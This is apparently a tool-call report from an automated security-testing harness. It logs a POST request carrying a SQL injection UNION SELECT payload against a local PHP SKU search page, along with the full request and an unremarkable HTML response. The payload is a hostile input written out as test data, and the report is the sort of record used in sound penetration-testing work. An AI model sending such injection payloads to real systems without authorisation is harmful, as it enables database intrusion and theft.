# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-2-1
- **Identifier**: test_sqli_union_select
- **Call ID**: 3EyL1JVafzAbIMR8mtrEaXw0KDl

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: search=test' UNION SELECT 1,2,3--
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_search.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8081/sku_search.php)
[info] request packet (292 bytes):
POST /sku_search.php HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 39
Content-Type: application/x-www-form-urlencoded

search=test%27+UNION+SELECT+1%2C2%2C3--
[info] remote 127.0.0.1:8081 is open
[info] dns: 168ns, connect: 280.853µs, server: 29.362266ms, total: 30.176122ms
[info] response: HTTP/1.1 200 OK (body size: 340)
[info] request packet [size:292] saved to /home/djx/yakit-projects/temp/http-request-1929453691.txt
[info] response packet [size:538] saved to /home/djx/yakit-projects/temp/http-response-2931456117.txt
[info] response packet (538 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 02:40:46 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 340

<!DOCTYPE html>
<html>
<head>
    <title>Search SKU</title>
</head>
<body>
    <h1>Search SKU</h1>
    <form method="post" action="sku_search.php">
        <input type="text" name="search" placeholder="Enter SKU or Name">
        <button type="submit">Search</button>
    </form>
        <p><a href="index.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
